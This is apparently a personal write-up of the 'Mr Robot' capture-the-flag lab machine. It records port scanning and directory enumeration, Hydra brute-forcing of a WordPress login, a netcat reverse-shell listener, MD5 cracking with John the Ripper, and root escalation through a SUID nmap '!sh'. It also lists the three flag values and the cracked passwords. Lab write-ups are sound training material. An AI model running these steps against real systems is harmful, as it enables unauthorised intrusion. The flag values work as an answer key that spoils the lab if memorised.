---
title: MR robot
updated: 2026-12-16 22:42:42Z
created: 2026-12-16 20:23:18Z
---

```
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-16 22:31 +0200
Nmap scan report for 10.48.189.246
Host is up (0.39s latency).
Not shown: 997 filtered tcp ports (no-response)
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 c0:65:14:87:69:e4:a4:e8:44:bf:c4:ea:06:0d:9c:8e (RSA)
|   256 04:62:06:12:2f:6e:dd:ea:64:ed:6e:04:d1:a7:3b:7f (ECDSA)
|_  256 1c:e8:18:a5:1f:7a:83:b6:47:86:c1:86:24:20:34:bb (ED25519)
80/tcp  open  http     Apache httpd
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache
443/tcp open  ssl/http Apache httpd
|_ssl-date: TLS randomness does not represent time
|_http-server-header: Apache
| ssl-cert: Subject: commonName=www.example.com
| Not valid before: 2015-09-16T10:45:03
|_Not valid after:  2025-09-13T10:45:03
|_http-title: Site doesn't have a title (text/html).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 58.75 seconds
```

# Website
![d139f0aee18a3320b691759be2220385.png](../_resources/d139f0aee18a3320b691759be2220385.png)

## Page source

```
<!doctype html>
<!--
\   //~~\ |   |    /\  |~~\|~~  |\  | /~~\~~|~~    /\  |  /~~\ |\  ||~~
 \ /|    ||   |   /__\ |__/|--  | \ ||    | |     /__\ | |    || \ ||--
  |  \__/  \_/   /    \|  \|__  |  \| \__/  |    /    \|__\__/ |  \||__
-->
<html class="no-js" lang="">
  <head>
    

    <link rel="stylesheet" href="css/A.main-600a9791.css.pagespeed.cf.mRTmtyw9GM.css">

    <script src="js/vendor/vendor-48ca455c.js.pagespeed.jm.V7Qfw6bd5C.js"></script>

    <script>var USER_IP='208.185.115.6';var BASE_URL='index.html';var RETURN_URL='index.html';var REDIRECT=false;window.log=function(){log.history=log.history||[];log.history.push(arguments);if(this.console){console.log(Array.prototype.slice.call(arguments));}};</script>

  </head>
  <body>
    <!--[if lt IE 9]>
      <p class="browserupgrade">You are using an <strong>outdated</strong> browser. Please <a href="http://browsehappy.com/">upgrade your browser</a> to improve your experience.</p>
    

    <!-- Google Plus confirmation -->
    <div id="app"></div>

    
    <script src="js/s_code.js.pagespeed.jm.I78cfHQpbQ.js"></script>
    <script src="js/main-acba06a5.js.pagespeed.jm.YdSb2z1rih.js"></script>
</body>
</html>

```

```
http://10.48.189.246/robots.txt
User-agent: *
fsocity.dic
key-1-of-3.txt

http://10.48.189.246/key-1-of-3.txt:
073403c8a58a1f80d943455fb30724b9

http://10.48.189.246/fsocity.dic
true
false
wikia
from
the
now
Wikia
extensions
scss
window
http
var
page
Robot
Elliot
styles
and
document
mrrobot
com
ago
function
eps1
null
chat
user
Special
GlobalNavigation
images
net
push
category
Alderson
lang
nocookie
ext
his
output
SLOTNAME
for
oasis
color
minute
css
beacon
common
1199146
Wiki
name
utmb
utma
this
day
Eps1
slot1
LeverageGuru
mediawiki
The
FLUSH
skin
cb1447363788
background
year
new
wiki
visualeditor
adslots2
categoryselect
Start
image
loader
text
Edit
edit
with
view
TOP
BOXAD
Wall
levels
Category
menu
skins
month
END
2015
BEGIN
days
hours
months
minutes
hour
PortableInfobox
founderemails
elem
wmu
Contributions
160
Chat
Message
bytes
load
https
logged
Add
toolbar
wgWikiVertical
editor
button
enable
that
script
quantcastLabels
ads
Random
SPOTLIGHT
FOOTER
PREFOOTER
options
not
User
article
wall
message
geo
all
years
your
set
result
600
exec
preMwLdrStA
ent
RegExp
cookie
png
file
type
has
RIGHT
key
language
Community
Angela
are
Please
html
location
Wellick
createElement
wgAfterContentAndJS
contribs
Page
talk
cache
him
you
Characters
Corp
usa
onhulu
Navigation
scpt
Skip
qevents
comscore
Darlene
changes
mov
x26gt
x26lt
hellofriend
History
More
edits
Fsociety
addButton
editbutton
filter
Search
Dead
Entertainment
width
when
since
height
body
Help
photo
data
header
shared
3Dfalse
Forum
show
Date
default
```

# Trying a directory brute force

## Gobuster

```
╰─❯ gobuster dir -u http://10.48.189.246 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt 
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.48.189.246
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/images               (Status: 301) [Size: 236] [--> http://10.48.189.246/images/]
/blog                 (Status: 301) [Size: 234] [--> http://10.48.189.246/blog/]
/rss                  (Status: 301) [Size: 0] [--> http://10.48.189.246/feed/]
/sitemap              (Status: 200) [Size: 0]
/login                (Status: 302) [Size: 0] [--> http://10.48.189.246/wp-login.php]
/0                    (Status: 301) [Size: 0] [--> http://10.48.189.246/0/]
/feed                 (Status: 301) [Size: 0] [--> http://10.48.189.246/feed/]
/video                (Status: 301) [Size: 235] [--> http://10.48.189.246/video/]
/image                (Status: 301) [Size: 0] [--> http://10.48.189.246/image/]
/atom                 (Status: 301) [Size: 0] [--> http://10.48.189.246/feed/atom/]
/wp-content           (Status: 301) [Size: 240] [--> http://10.48.189.246/wp-content/]
/admin                (Status: 301) [Size: 235] [--> http://10.48.189.246/admin/]
/audio                (Status: 301) [Size: 235] [--> http://10.48.189.246/audio/]
/intro                (Status: 200) [Size: 516314]
/wp-login             (Status: 200) [Size: 2613]
/css                  (Status: 301) [Size: 233] [--> http://10.48.189.246/css/]
/rss2                 (Status: 301) [Size: 0] [--> http://10.48.189.246/feed/]
/license              (Status: 200) [Size: 309]
/wp-includes          (Status: 301) [Size: 241] [--> http://10.48.189.246/wp-includes/]
/js                   (Status: 301) [Size: 232] [--> http://10.48.189.246/js/]
/Image                (Status: 301) [Size: 0] [--> http://10.48.189.246/Image/]
Progress: 1454 / 220561 (0.66%)^C
[!] Keyboard interrupt detected, terminating.
Progress: 1460 / 220561 (0.66%)
===============================================================
Finished
===============================================================
```

```
http://10.48.189.246/wp-login
```

# Using burpsuite to brute force

```
OST /wp-login.php HTTP/1.1
Host: 10.48.189.246
Content-Length: 98
Cache-Control: max-age=0
Accept-Language: en-GB,en;q=0.9
Origin: http://10.48.189.246
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://10.48.189.246/wp-login
Accept-Encoding: gzip, deflate, br
Cookie: wordpress_test_cookie=WP+Cookie+check
Connection: keep-alive

log=one&pwd=two&wp-submit=Log+In&redirect_to=http%3A%2F%2F10.48.189.246%2Fwp-admin%2F&testcookie=1
```

## Using hydra to brute force + burp intel

```
╰─❯ hydra -L fsocity.dict -p test 10.48.189.246 http-post-form "/wp-login.php:log=^USER^&pwd=^PWD^:Invalid username" -t 30
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-16 23:13:05
[DATA] max 30 tasks per 1 server, overall 30 tasks, 101064 login tries (l:101064/p:1), ~3369 tries per task
[DATA] attacking http-post-form://10.48.189.246:80/wp-login.php:log=^USER^&pwd=^PWD^:Invalid username

[80][http-post-form] host: 10.48.189.246   login: Elliot   password: test
```

```
╰─❯ hydra -l Elliot -P fsocity.dict 10.48.189.246 http-post-form "/wp-login.php:log=^USER^&pwd=^PWD^:The password you entered for the username" -t 30
```

```
Password
ER28-0652
```

# reverse shell
```
╰─❯ sudo nc -lvnp 5353
Listening on 0.0.0.0 5353
```

![286c75841d1498873cc20d1db60e9a88.png](../_resources/286c75841d1498873cc20d1db60e9a88.png)

```
╰─❯ sudo nc -lvnp 5353
Listening on 0.0.0.0 5353
Connection received on 10.48.189.246 45642
Linux ip-10-48-189-246 5.15.0-139-generic #149~20.04.1-Ubuntu SMP Wed Apr 16 08:29:56 UTC 2025 x86_64 x86_64 x86_64 GNU/Linux
 21:49:44 up  1:25,  0 users,  load average: 1.34, 1.29, 1.11
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=1(daemon) gid=1(daemon) groups=1(daemon)
/bin/sh: 0: can't access tty; job control turned off
$ 
```

```
$ cat key-2-of-3.txt
cat: key-2-of-3.txt: Permission denied
$ ls
key-2-of-3.txt
password.raw-md5
$ cat password.raw-md5
robot:c3fcd3d76192e4007dfb496cca67e13b
$ 
```

# Using John the ripper 
```
╰─❯ cat md5.hash 
───────┬─────────────────────────────────────────────────────────────────────────────────────
       │ File: md5.hash
───────┼─────────────────────────────────────────────────────────────────────────────────────
   1   │ c3fcd3d76192e4007dfb496cca67e13b
───────┴─────────────────────────────────────────────────────────────────────────────────────
```

```
╰─❯ john md5.hash --wordlist=fsocity.dict --format=Raw-MD5 
Using default input encoding: UTF-8
Loaded 1 password hash (Raw-MD5 [MD5 256/256 AVX2 8x3])
Warning: no OpenMP support for this hash type, consider --fork=16
Press 'q' or Ctrl-C to abort, almost any other key for status
abcdefghijklmnopqrstuvwxyz (?)     
1g 0:00:00:00 DONE (2026-12-17 00:25) 100.0g/s 38400p/s 38400c/s 38400C/s true..hacker
Use the "--show --format=Raw-MD5" options to display all of the cracked passwords reliably
Session completed.
```

```
$ /bin/bash
su robot
Password: abcdefghijklmnopqrstuvwxyz
ls
key-2-of-3.txt
password.raw-md5
whoami
robot
```


```
cat key-2-of-3.txt
822c73956184f694993bede3eb39f959
```

# Escalating to the root User

SUID binaries ==> Set you as root user
```
find / -perm +6000 2>/dev/null | grep "/bin/"

/usr/local/bin/nmap
```


```
https://gtfobins.org/

```

```
$ /bin/bash
/usr/local/bin/nmap --interactive
Starting nmap V. 3.81 ( http://www.insecure.org/nmap/ )
Welcome to Interactive Mode -- press h <enter> for help
nmap> !sh
```


```
whoami
root
cat /root/key-3-of-3.txt
04787ddef27c3dee1ee161b21670b4e4
```